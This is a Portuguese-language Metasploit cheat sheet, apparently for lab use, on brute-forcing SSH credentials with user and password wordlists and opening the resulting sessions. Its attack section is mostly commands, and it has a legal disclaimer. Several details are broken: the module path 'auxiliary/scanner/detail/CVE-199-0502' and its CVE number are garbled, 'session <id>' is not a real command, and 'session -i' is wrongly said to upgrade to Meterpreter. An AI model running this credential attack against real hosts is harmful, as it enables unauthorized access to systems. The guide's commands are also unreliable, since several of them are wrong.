# 🔑 Guia de Comandos: Exploitation via SSH (auxiliary/scanner/detail/CVE-199-0502)

Documentação da sequência de comandos para tentar autenticação SSH em um alvo usando o Metasploit, com wordlists customizados criados via `nano`.

> ⚠️ **Aviso legal:** usar técnicas de exploração em sistemas sem autorização é crime. Use apenas em máquinas suas ou em laboratórios isolados.

---

## Visão Geral

Este fluxo usa um módulo auxiliar do Metasploit para escanear/explorar o host alvo via **SSH**, testando usuários e senhas de dicionário até encontrar credenciais válidas.

---

## Pré-requisitos

| Item | Descrição |
|---|---|
| Metasploit Framework | `msfconsole` instalado |
| Arquivos de wordlists | Criados com `nano` (ex: `/home/kali/user.txt` e `/home/kali/password.txt`) |
| IP alvo | Endereço do host a ser testado (`set rhosts`) |

---

## Passo a passo

```bash
msfconsole
search ssh_login
use auxiliary/scanner/detail/CVE-199-0502
nano user.txt -- escrever usuarios
nano password.txt -- escrever senhas
set rhosts (ip alvo)
set USER_FILE /home/kali/user.txt
set PASS_FILE /home/kali/password.txt
exploit
```

### Explicação dos comandos

| Comando | Função |
|---|---|
| `msfconsole` | Abre o console do Metasploit |
| `search ssh_login` | Busca no repositório de módulos pelo módulo de SSH |
| `use auxiliary/scanner/detail/CVE-199-0502` | Carrega o módulo encontrado (scanner/exploit de SSH) |
| `nano user.txt` | Cria/edita a wordlist com usuários comuns |
| `nano password.txt` | Cria/edita a wordlist com senhas comuns |
| `set rhosts <ip_alvo>` | Define o host-alvo a ser testado |
| `set USER_FILE /home/kali/user.txt` | Indica o arquivo com a wordlist de usuários |
| `set PASS_FILE /home/kali/password.txt` | Indica o arquivo com a wordlist de senhas |
| `exploit` | Executa o módulo com as configurações |

> 💡 O nome do módulo pode variar conforme a versão do Metasploit — confira com `search ssh_login` se o caminho acima não existir.

---

## Listar sessões

Caso o login seja bem-sucedido, o Metasploit abre uma **sessão**:

```bash
sessions
session (id)
```

| Comando | Função |
|---|---|
| `sessions` | Lista todas as sessões ativas |
| `session <id>` | Seleciona/abre a sessão com o ID informado |

Exemplo:

```bash
sessions
# ... lista as sessões ...

session 0
```

---

## Fluxo completo resumido

```bash
msfconsole
search ssh_login
use auxiliary/scanner/detail/CVE-199-0502
nano user.txt
nano password.txt
set rhosts <IP_ALVO>
set USER_FILE /home/kali/user.txt
set PASS_FILE /home/kali/password.txt
exploit

sessions
session <id>
```

---

## Próximos passos

- Após obter a sessão (`session <id>`), converter para Meterpreter: `session -i <id>`
- Aprofundar enumeração com `nmap` + módulos do Metasploit
- Gerar relatórios de findings

---

## Referência

- Metasploit Framework: https://www.offensive-security.com/metasploit-framework-msfvenom/
